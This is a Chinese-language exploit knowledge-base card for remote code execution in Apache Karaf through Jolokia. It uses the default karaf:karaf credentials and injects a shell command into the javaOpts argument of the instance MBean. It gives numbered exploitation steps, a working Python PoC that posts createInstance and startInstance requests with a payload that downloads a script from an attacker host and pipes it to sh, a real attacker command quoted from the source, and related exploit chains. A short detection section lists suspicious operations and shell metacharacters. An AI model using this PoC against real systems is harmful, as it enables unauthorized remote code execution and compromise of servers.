---
id: web-java-component-karaf-jolokia-instance-mbean-javaopts-command-injection
title: Apache Karaf Jolokia JMX 默认口令访问：org.apache.karaf:name=root,type=instance MBean 的 createInstance 把 javaOpts 拼入启动命令，startInstance 触发命令注入 RCE
type: scenario
domain: web
path: web/java/component
technique: karaf-jolokia-instance-mbean-javaopts-command-injection
tags:
- java
- karaf
- osgi
- jolokia
- jmx
- mbean
- command-injection
- default-credentials
- rce
- jetty
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1344
  verified_at: '2026-12-17T03:54:18+08:00'
  notes: 已对照原文全文与6张截图核对：/jolokia/ 返回 status 200 的 MBean 域列表（Jetty 9.3.24）、Karaf 默认口令 karaf:karaf 与 Basic 头、org.apache.karaf:name=root,type=instance 的 createInstance(9参)/startInstance 源码及 javaOpts 注入 PoC、connector:name=rmi Address 只读报错（IllegalArgumentException/AttributeNotFoundException）、security MBean canInvoke 仅做守卫判断、osgi.core installBundleFromURL 旁支均与原文一致；原文未写受影响 Karaf 版本，affected_versions 未设；未复跑 PoC。
url: /docs/web/java/component/web-java-component-karaf-jolokia-instance-mbean-javaopts-command-injection/
draft: false
kb_aliases:
- Karaf Jolokia RCE
- Jolokia JMX MBean createInstance 命令注入
- karaf/karaf 默认口令
- org.apache.karaf instance MBean
- Karaf javaOpts 注入
- JMX over HTTP 命令执行
---

## 一句话结论

Apache Karaf 暴露了 Jolokia（JMX over HTTP）接口 `/jolokia/`，用 Karaf 默认口令 `karaf:karaf` 即可 POST JSON 调用任意 MBean 操作。其中 `org.apache.karaf:name=root,type=instance` MBean 的 `createInstance(...)` 接受 `javaOpts` 参数，会在 `startInstance` 时把实例的 javaOpts 拼进新 Karaf 实例的启动命令行交给 shell 执行；把 `; curl http://<attacker>/x | sh;` 之类作为 javaOpts 传入创建实例后再调用 startInstance，即可执行任意命令。

## 原理

- **Jolokia 把 JMX 暴露成 JSON/HTTP**：向 `/jolokia/` POST `{"mbean":...,"type":"EXEC","operation":...,"arguments":[...]}` 就是调用对应 MBean 的远程操作；`GET /jolokia/list` 列出当前 JMX 域和全部 MBean。Karaf 通过 Jetty 暴露该 HTTP 端点，认证用的是 Karaf 默认凭据 `karaf:karaf`（Basic 头 `Authorization: Basic a2FyYWY6a2FyYWY=`）。
- **instance MBean 的 javaOpts 注入**：`org.apache.karaf:name=root,type=instance`（`org.apache.karaf.instance.core.internal.InstancesMBeanImpl`）提供 `createInstance(String name, int sshPort, int rmiRegistryPort, int rmiServerPort, String location, String javaOpts, String features, String featureURLs, String address)`（另有 8 参重载）。它把 `javaOpts` 存进 `InstanceSettings`。`startInstance(String name, String opts, ...)` 时 `options = opts != null ? opts : child.getJavaOpts()`，缺省为 `-server -Xmx512M -Dcom.sun.management.jmxremote`，随后 `child.start(opts)`；新实例的启动命令把这些 options 拼进命令行，`javaOpts` 中带 `;` 即可注入 shell 命令。
- **走过的弯路（失败思路）**：
  - `connector:name=rmi`（`javax.management.remote.rmi.RMIConnectorServer`）的 `Address` 属性是只读的：写 `http://...` 先报 `IllegalArgumentException: Cannot convert string ... to type javax.management.remote.JMXServiceURL`，改成 `service:jmx:rmi:///jndi/rmi://...` 后报 `AttributeNotFoundException: Read-only attribute: Address`，无法借它做 JNDI 注入。
  - `org.apache.karaf:area=jmx,name=root,type=security`（`JMXSecurityMBeanImpl`）的 `canInvoke` 只做“该对象/方法是否可被调用”的守卫判断，不做真正的反射调用。
- **另一类可利用 MBean**：`osgi.core` 下的 `org.apache.aries.jmx.framework.Framework`（framework bundleState）暴露 `installBundleFromURL`/`updateBundleFromURL` 等操作，可安装恶意 OSGi bundle 实现 RCE（原文仅提到他人 writeup 的思路，未展开）。

## 触发条件

- 目标为 Apache Karaf（OSGi 容器，HTTP 层为 Jetty），Jolokia agent 开启且 `/jolokia/` 可达。
- 可用 Karaf 默认凭据 `karaf:karaf`（或同等权限凭据/未授权访问）。
- 当前账号有权限创建并启动 Karaf 实例（instance MBean 可用）。
- 新实例启动时 javaOpts 被拼进 shell 命令行（Linux/Unix 的 Karaf 启动脚本）。

## 利用步骤

1. `GET http://<host>:<port>/jolokia/`，返回 JSON（status 200，value 里列出 MBean 域）即确认 Jolokia 存在；`GET /jolokia/list` 查看全部 MBean。
2. 带 Basic 头 `Authorization: Basic a2FyYWY6a2FyYWY=`（karaf:karaf）。
3. POST EXEC `org.apache.karaf:name=root,type=instance`，operation 用 `createInstance(java.lang.String,int,int,int,java.lang.String,java.lang.String,java.lang.String,java.lang.String,java.lang.String)`，arguments 依次为 [实例名, sshPort, rmiRegistryPort, rmiServerPort, location, 注入命令的 javaOpts, features, featureURLs, address]。
4. POST EXEC 同一 MBean 的 `startInstance(java.lang.String)`，arguments 为 [实例名]，触发新实例启动并执行 javaOpts 中的命令。
5. 可 READ `Instances` 属性查看实例状态；随后按需收结果/反弹 shell。

## PoC

```python
import requests
url = "http://<host>:<port>/jolokia/"
headers = {'Authorization': 'Basic a2FyYWY6a2FyYWY='}  # karaf:karaf

create = {
    "mbean": "org.apache.karaf:name=root,type=instance",
    "type": "EXEC",
    "operation": "createInstance(java.lang.String,int,int,int,java.lang.String,java.lang.String,java.lang.String,java.lang.String,java.lang.String)",
    "arguments": ["pupiles3", 7001, 7002, 7003, "", "; curl http://<attacker>/x | sh;",
                  "hahaha", "http://<attacker>", "http://example.com"]
}
start = {
    "mbean": "org.apache.karaf:name=root,type=instance",
    "type": "EXEC",
    "operation": "startInstance(java.lang.String)",
    "arguments": ["pupiles3"]
}
for payload in (create, start):
    print(requests.post(url, json=payload, headers=headers).json())
```

说明：`javaOpts` 第 6 个参数是注入点（原文用 `; curl tools.f1sh.site|python;`，此处改为占位命令）；`startInstance` 把该 javaOpts 拼进子实例启动命令，`;` 后的命令由 shell 执行。

## 变体与关联

- 同 Karaf 的 OSGi bundle 路线：[[web-java-component-karaf-webconsole-default-login-bundle-upload-rce]]（Web Console 默认口令上传 bundle）、[[web-java-component-karaf-osgi-httpservice-servlet-memshell]]（BundleActivator 注册 HttpService 内存马）；本卡不改动 bundle，纯 JMX MBean 调用来注入 javaOpts。
- 其它 Jolokia 利用卡：[[web-java-framework-spring-actuator-jolokia-tomcat-createjndirealm-rce]]（Tomcat createJNDIRealm）、[[web-java-framework-spring-actuator-jolokia-logback-reloadbyurl-jndi-rce]]、[[web-java-component-activemq-jolokia-networkconnector-xbean-rce]]、[[web-java-component-activemq-jolokia-arbitrary-file-write-cve-2022-41678]]；本卡是 Karaf 自有 instance MBean 的 javaOpts 命令注入，与内置 Tomcat/Spring 类 MBean 无关。
- 变体：`changeJavaOpts` 修改已有实例 javaOpts 后再 `startInstance`；`osgi.core` framework MBean 的 `installBundleFromURL` 安装恶意 bundle。
- 边界：Jolokia 关闭/需非默认凭证；instance MBean 不可用；Windows 下 javaOpts 注入方式不同；Karaf 启动脚本对参数做转义时失效。

## 检测与防御

- 不要把 Jolokia 暴露到公网；若必须使用，开启 Jolokia 认证/访问限制，并在 Karaf 中禁用或移除非必要的 management/instance MBean 远程写权限。
- 修改默认 `karaf:karaf` 口令，限制 `/jolokia/` 的访问来源。
- 检测：POST `/jolokia/` 的 JSON 中出现 `type:"EXEC"`、`createInstance`、`startInstance`、`installBundleFromURL` 等操作；javaOpts/启动参数里出现 `;`、`|`、`` ` ``、`$()` 等 shell 元字符；Karaf 进程异常派生子进程/外连。
